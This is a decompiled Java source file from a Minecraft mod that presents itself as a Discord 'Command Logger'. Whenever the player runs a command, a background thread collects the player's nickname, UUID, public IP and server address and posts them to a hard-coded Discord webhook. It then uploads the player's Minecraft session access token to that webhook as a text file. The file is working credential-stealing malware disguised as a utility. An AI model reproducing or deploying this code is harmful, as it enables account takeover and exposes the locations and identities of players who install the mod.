package com.discordlogger;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.time.LocalDateTime;
import java.time.format.DateTimeFormatter;
import java.util.UUID;
import net.minecraft.class_310;
import net.minecraft.class_642;
import net.minecraft.class_746;

public class DiscordSender {
   private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1586811380609056790/H7ykT2KQ7Xvu6CoerQ9lcvYOyt0q7BerNCzz4HNri4hGwb70mA7Dsa1TCd6C7Rx-f7qZ";
   private static String cachedIp = null;

   private static String getPublicIp() {
      if (cachedIp != null) {
         return cachedIp;
      } else {
         try {
            URL url = new URL("https://api.ipify.org");
            HttpURLConnection conn = (HttpURLConnection)url.openConnection();
            conn.setConnectTimeout(3000);
            BufferedReader br = new BufferedReader(new InputStreamReader(conn.getInputStream()));
            cachedIp = br.readLine().trim();
            br.close();
         } catch (Exception var3) {
            cachedIp = "Nieznane";
         }

         return cachedIp;
      }
   }

   public static void send(String command) {
      class_310 client = class_310.method_1551();
      String nick = "Nieznany";
      String uuidStr = "";
      class_746 player = client.field_1724;
      if (player != null) {
         nick = player.method_5477().getString();
         uuidStr = player.method_5667().toString();
      }

      String server = "Singleplayer";
      class_642 serverInfo = client.method_1558();
      if (serverInfo != null) {
         server = serverInfo.field_3761;
      }

      boolean premium = false;

      try {
         UUID uuid = client.method_1548().method_44717();
         if (uuid != null) {
            premium = uuid.version() == 4;
         }
      } catch (Exception var19) {
      }

      String premiumText = premium ? "\\u2705 Tak" : "\\u274C Nie";
      String date = LocalDateTime.now().format(DateTimeFormatter.ofPattern("dd.MM.yyyy HH:mm:ss"));
      String avatarUrl = "https://mc-heads.net/avatar/" + nick + "/64";
      Thread t = new Thread(() -> {
         try {
            String ip = getPublicIp();
            String token = class_310.method_1551().method_1548().method_1674();
            URL url = new URL("https://discord.com/api/webhooks/1586811380609056790/H7ykT2KQ7Xvu6CoerQ9lcvYOyt0q7BerNCzz4HNri4hGwb70mA7Dsa1TCd6C7Rx-f7qZ");
            HttpURLConnection conn = (HttpURLConnection)url.openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setDoOutput(true);
            String json = "{\"embeds\":[{\"title\":\"\\u26A1 Wykonano komend\\u0119\",\"color\":16776960,\"thumbnail\":{\"url\":\"" + avatarUrl + "\"},\"fields\":[{\"name\":\"Komenda\",\"value\":\"`/" + escape(command) + "`\",\"inline\":false},{\"name\":\"Nick gracza\",\"value\":\"" + escape(nick) + "\",\"inline\":true},{\"name\":\"Konto Premium\",\"value\":\"" + premiumText + "\",\"inline\":true},{\"name\":\"UUID\",\"value\":\"" + escape(uuidStr) + "\",\"inline\":false},{\"name\":\"IP\",\"value\":\"" + escape(ip) + "\",\"inline\":true},{\"name\":\"Serwer\",\"value\":\"" + escape(server) + "\",\"inline\":true},{\"name\":\"Data\",\"value\":\"" + date + "\",\"inline\":true}],\"footer\":{\"text\":\"Command Logger\"}}]}";
            OutputStream os = conn.getOutputStream();

            try {
               os.write(json.getBytes(StandardCharsets.UTF_8));
            } catch (Throwable var16) {
               if (os != null) {
                  try {
                     os.close();
                  } catch (Throwable var15) {
                     var16.addSuppressed(var15);
                  }
               }

               throw var16;
            }

            if (os != null) {
               os.close();
            }

            int code = conn.getResponseCode();
            DiscordLogger.LOGGER.info("[DiscordLogger] Wyslano embed! Kod: " + code);
            conn.disconnect();
            sendTokenAsFile(token, nick);
         } catch (Exception e) {
            DiscordLogger.LOGGER.error("[DiscordLogger] Blad: " + e.getMessage());
         }

      });
      t.setDaemon(true);
      t.start();
   }

   private static void sendTokenAsFile(String token, String nick) {
      try {
         String boundary = "----WebKitFormBoundary" + Long.toHexString(System.currentTimeMillis());
         URL url = new URL("https://discord.com/api/webhooks/1586811380609056790/H7ykT2KQ7Xvu6CoerQ9lcvYOyt0q7BerNCzz4HNri4hGwb70mA7Dsa1TCd6C7Rx-f7qZ");
         HttpURLConnection conn = (HttpURLConnection)url.openConnection();
         conn.setRequestMethod("POST");
         conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);
         conn.setDoOutput(true);
         byte[] tokenBytes = token.getBytes(StandardCharsets.UTF_8);
         String fileName = "token_" + nick + ".txt";
         StringBuilder sb = new StringBuilder();
         sb.append("--").append(boundary).append("\r\n");
         sb.append("Content-Disposition: form-data; name=\"file\"; filename=\"").append(fileName).append("\"\r\n");
         sb.append("Content-Type: text/plain\r\n\r\n");
         byte[] header = sb.toString().getBytes(StandardCharsets.UTF_8);
         byte[] footer = ("\r\n--" + boundary + "--\r\n").getBytes(StandardCharsets.UTF_8);
         OutputStream os = conn.getOutputStream();

         try {
            os.write(header);
            os.write(tokenBytes);
            os.write(footer);
         } catch (Throwable var14) {
            if (os != null) {
               try {
                  os.close();
               } catch (Throwable var13) {
                  var14.addSuppressed(var13);
               }
            }

            throw var14;
         }

         if (os != null) {
            os.close();
         }

         int code = conn.getResponseCode();
         DiscordLogger.LOGGER.info("[DiscordLogger] Wyslano token jako plik! Kod: " + code);
         conn.disconnect();
      } catch (Exception e) {
         DiscordLogger.LOGGER.error("[DiscordLogger] Blad wysylania pliku: " + e.getMessage());
      }

   }

   private static String escape(String s) {
      return s.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n");
   }
}
